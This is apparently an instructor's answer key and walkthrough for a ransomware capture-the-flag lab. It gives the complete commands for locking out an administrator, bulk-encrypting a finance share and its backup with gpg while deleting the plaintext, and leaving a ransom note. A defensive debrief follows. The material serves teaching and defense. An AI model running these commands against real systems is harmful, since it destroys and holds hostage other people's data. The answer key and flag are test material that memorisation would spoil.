# Instructor notes, full solution walkthrough & debrief

This CTF is a controlled, localhost-only illustration of **MITRE ATT&CK
T1486 - Data Encrypted for Impact**, run against generated data inside a
throwaway container.

- **Part 1** — Answer key (what the grader accepts)
- **Part 2** — Full solution walkthrough with complete commands (spoilers)
- **Part 3** — Defensive debrief

---

## Part 1 - Answer key

Six checks (authoritative source: `scripts/grader.py`). A passing run leaves
the box in this end-state:

| # | Check | Passing end-state |
|---|-------|-------------------|
| 1 | Initial access | Satisfied as soon as the player can run `check-mission`. |
| 2 | CISO locked out | The `ciso` password hash in `/etc/shadow` no longer matches the one recorded at build time. Changed from inside the box with `passwd`. |
| 3 | Finance encrypted | Every file under `/srv/finance` is OpenPGP ciphertext - including the dotfile `.q4-forecast-DRAFT.csv` - and no plaintext remains. |
| 4 | Backup encrypted | `/srv/backups` contains no plaintext tarball. |
| 5 | Reversible | Using material in `~/.decryptor` (and/or the keyring), the grader can decrypt every record back to its original bytes. |
| 6 | Ransom note | File at **exactly** `/home/ciso/RANSOM_NOTE` exists, is non-empty, and contains the characters `15`. |

Notes for grading:

- **This walkthrough uses symmetric encryption** (`gpg -c` with a passphrase).
- **Check 5** exists so the exercise isn't just "destroy the data." The
  passphrase must be saved in `~/.decryptor` (first line = passphrase) so the
  grader can prove recovery.
- A student who reads all three inbox messages has everything they need: the
  CEO mail names the target, IT-ops names the backup, the CFO mail names the
  hidden forecast file.

---

## Part 2 - Full solution walkthrough (complete commands)

Symmetric encryption only: one passphrase locks and unlocks everything.

**Tip:** your shell may start in `/`. Prefer absolute paths (`/home/ciso/...`)
so files land where the grader expects them.

### 0. Start the lab and get in

On your host machine:

```bash
# from the ctf/ directory
docker compose up -d --build

# connect
ssh ciso@localhost -p 2222
# password: iLoVecAmPing88!
```

You should see the motd about unread messages and `check-mission`.

### 1. Reconnaissance — read the inbox

```bash
ls /home/ciso/inbox
cat /home/ciso/inbox/*
```

What you learn:

- **CEO**: Encrypt everything on the finance share; do not lock the company out of its own books.
- **CFO**: Keep the folder layout. Names the hidden file `.q4-forecast-DRAFT.csv`. Reminds you the only offline copy is the nightly job in `/srv/backups`.
- **IT-ops**: Nightly backup is a plain `.tar.gz` in `/srv/backups` (compressed, **not** encrypted).

Confirm targets:

```bash
ls -la /srv/finance
find /srv/finance -type f
ls -la /srv/backups
```

You should see `2026/`, `payroll/`, `invoices/`, `bank/`, a README, the hidden
`.q4-forecast-DRAFT.csv`, and a single `finance-nightly-*.tar.gz` under backups.

### 2. Lock the CISO out (check 2)

```bash
passwd
# Enter a new password twice (remember it for this session)
```

The grader only checks that the hash in `/etc/shadow` changed. You do not need
to tell it the new password.

### 3. Prepare your passphrase (needed for check 5)

**Watch the hyphen:** it is `mkdir -p`, not `mkdir p`.

```bash
mkdir -p /home/ciso/.decryptor
chmod 700 /home/ciso/.decryptor

# First line of this file = the passphrase the grader will use
echo 'correct-horse-battery-staple-rei1' > /home/ciso/.decryptor/passphrase
chmod 600 /home/ciso/.decryptor/passphrase
```

Use this same passphrase for every encrypt command below. You may choose a
different passphrase; just keep it consistent and leave it in that file.

### 4. Encrypt every financial record (check 3)

Encrypt, then delete the plaintext. The grader requires OpenPGP ciphertext for
**every** file under `/srv/finance`, including the hidden one.

```bash
find /srv/finance -type f ! -name '*.gpg' -print0 | while IFS= read -r -d '' f; do
  gpg --batch --yes --pinentry-mode loopback \
      --passphrase-file /home/ciso/.decryptor/passphrase \
      -c --cipher-algo AES256 "$f" \
  && rm -f "$f"
done
```

Verify:

```bash
find /srv/finance -type f
# every path should end in .gpg

file /srv/finance/payroll/payroll-2026-10.csv.gpg
# should mention PGP / encrypted
```

If the finance check later mentions `.q4-forecast-DRAFT.csv`, you missed the
hidden file — `ls -la /srv/finance` and encrypt it the same way.

### 5. Encrypt the nightly backup (check 4)

```bash
gpg --batch --yes --pinentry-mode loopback \
    --passphrase-file /home/ciso/.decryptor/passphrase \
    -c --cipher-algo AES256 /srv/backups/finance-nightly-2026-10-28.tar.gz \
&& rm -f /srv/backups/finance-nightly-2026-10-28.tar.gz
```

Confirm only the `.gpg` remains:

```bash
ls -la /srv/backups
```

### 6. Leave the ransom note (check 6)

The grader opens **exactly** this path:

```
/home/ciso/RANSOM_NOTE
```

Rules:

- Exact name: `RANSOM_NOTE` (no `.txt`, no different case)
- Must be a regular file in `/home/ciso/`
- Non-empty
- Body must contain the characters `15` (the demand **figure** = the number 15; a `$` is optional)

Because the shell often starts in `/`, create it with the absolute path:

```bash
echo "Pay 15 million or the data stays locked." > /home/ciso/RANSOM_NOTE

# confirm it is really there
ls -la /home/ciso/RANSOM_NOTE
cat /home/ciso/RANSOM_NOTE
```

If `check-mission` still says `~/RANSOM_NOTE not found`, you almost certainly
have a different filename or location. Fix with:

```bash
rm -rf /home/ciso/RANSOM_NOTE
echo "Pay 15 million or the data stays locked." > /home/ciso/RANSOM_NOTE
ls -la /home/ciso/RANSOM_NOTE
```

### 7. Final check — get the flag

```bash
check-mission
```

Expected:

```
  [PASS] Initial access to rei1 established
  [PASS] CISO account password changed - defender locked out
  [PASS] All financial records encrypted (/srv/finance)
  [PASS] Nightly backup encrypted (/srv/backups)
  [PASS] Encryption is reversible with your own key (you hold a working decryptor)
  [PASS] Ransom note left in home directory (~/RANSOM_NOTE)

  Score: 6/6

  Mission complete. ...
  Flag: REI{T1486_impact_through_encryption}
```

### Common failure modes (from real runs)

| Symptom | Cause | Fix |
|--------|--------|-----|
| `mkdir: cannot create directory 'p': Permission denied` | Typed `mkdir p` instead of `mkdir -p` | Use the hyphen: `mkdir -p /home/ciso/.decryptor` |
| `sudo: not allowed` for mkdir | `ciso` can only sudo the grader | Don't use sudo; write under `/home/ciso` |
| Finance FAIL mentions `.q4-forecast-DRAFT.csv` | Hidden file not encrypted | `ls -la /srv/finance` then encrypt + `rm` that file |
| Backup FAIL | Left the plaintext `.tar.gz` | Encrypt it and `rm` the original |
| Reversible FAIL | Passphrase not in `~/.decryptor` | `echo 'your-pass' > /home/ciso/.decryptor/passphrase` (first line only) |
| Ransom FAIL: `~/RANSOM_NOTE not found` | Wrong path, name, or extension | `echo "Pay 15 million..." > /home/ciso/RANSOM_NOTE` |
| Ransom FAIL: does not mention demand amount | Body missing the digits `15` | Put the number 15 in the note (dollar sign optional) |
| `gpg` keeps asking for a passphrase | Interactive pinentry in a non-interactive loop | Always pass `--batch --pinentry-mode loopback --passphrase-file ...` |
| SSH host key warning after reset | Container rebuilt | On your host: `ssh-keygen -R "[localhost]:2222"` |

### All commands in one block (after SSH login)

```bash
# 1) lock out the real CISO (interactive)
passwd

# 2) save passphrase for the grader
mkdir -p /home/ciso/.decryptor
chmod 700 /home/ciso/.decryptor
echo 'correct-horse-battery-staple-rei1' > /home/ciso/.decryptor/passphrase
chmod 600 /home/ciso/.decryptor/passphrase

# 3) encrypt every finance file; delete plaintext
find /srv/finance -type f ! -name '*.gpg' -print0 | while IFS= read -r -d '' f; do
  gpg --batch --yes --pinentry-mode loopback \
      --passphrase-file /home/ciso/.decryptor/passphrase \
      -c --cipher-algo AES256 "$f" \
  && rm -f "$f"
done

# 4) encrypt backup; delete plaintext
gpg --batch --yes --pinentry-mode loopback \
    --passphrase-file /home/ciso/.decryptor/passphrase \
    -c --cipher-algo AES256 /srv/backups/finance-nightly-2026-10-28.tar.gz \
&& rm -f /srv/backups/finance-nightly-2026-10-28.tar.gz

# 5) ransom note at the EXACT path the grader opens
echo "Pay 15 million or the data stays locked." > /home/ciso/RANSOM_NOTE

# 6) grade
check-mission
```

---

## Part 3 - Defensive debrief

The point of running the attack is to feel where it would have broken against
a prepared defender. Walk each step with the blue team.

### Entry: stolen admin credentials
The scenario begins with the CISO's credentials already phished. Everything
downstream depends on that single foothold.
- **Phishing-resistant MFA** (FIDO2/WebAuthn) on privileged accounts makes a
  stolen password insufficient on its own.
- **Don't reuse human admin credentials for service/SSH access.** Separate,
  scoped accounts limit what one compromised identity can reach.
- **Just-in-time / brokered admin access** means the account isn't standing
  privilege an attacker can sit on.

### Step: locking out the real administrator (`passwd`)
A local password change is only possible because the account is a local
mutable credential on the host.
- **Centralized identity** (SSO/LDAP, keys managed centrally) removes the
  attacker's ability to quietly rotate a local secret.
- **Alert on credential changes to privileged accounts** — a password change on
  the CISO account at 2am is a high-signal event.
- **Break-glass / recovery accounts** stored offline mean a single lockout
  doesn't cost you the host.

### Step: mass-encrypting the finance share
This is the loud part, and the most detectable.
- **Behavioral EDR** flags a single process rewriting hundreds of files and
  replacing them with high-entropy blobs — the signature of bulk encryption.
- **Canary / honeyfiles** in the share trip the instant they're touched.
- **File-integrity monitoring** on `/srv/finance` catches the churn.
- **Least privilege** so no one account can rewrite the entire share limits
  blast radius — note how one account here owns everything.

### Step: encrypting the backup
The attack only reached the backup because it was online, writable, and
plaintext next to the production data.
- **3-2-1 backups** with at least one copy **offline or immutable**
  (object-lock / WORM / air-gapped). An attacker who owns production still
  can't reach or overwrite those.
- **Backups the production account cannot delete or encrypt.** Separate
  credentials and network path.
- **Versioning** so even an encrypted-over backup can be rolled back.

### Step: the ransom demand
Withholding the key for payment is the "impact" in Data Encrypted for Impact.
- The correct response is an **incident-response plan**, not payment: isolate,
  preserve evidence, **restore from an immutable backup**.
- **Egress monitoring** catches the common double-extortion exfil step.
- Tabletop this in advance so the decision isn't made under pressure.

### The big-picture lesson
The whole operation worked because of a single over-privileged account, flat
access to both live data and its only backup, and no behavioral alerting on a
host (`rei1`) whose blast radius was the entire finance function. Fixing any
one of those — immutable backups, MFA, least privilege, or encryption-behavior
detection — breaks the chain.

---

## Discussion questions

1. Which **single** control, added beforehand, would have done the most to
   blunt this attack? Defend your choice.
2. The attacker used the company's own nightly job as a second target. Why is
   an unencrypted, online backup sometimes as dangerous as the live data?
3. Bulk encryption is the noisiest action. What exactly could a defender
   monitor to catch it while it's still running?
4. Same primitive (`gpg` over a folder of files) is protective in one context
   and destructive in another. What actually distinguishes the two — who holds
   the key, consent of the data owner, or something else?
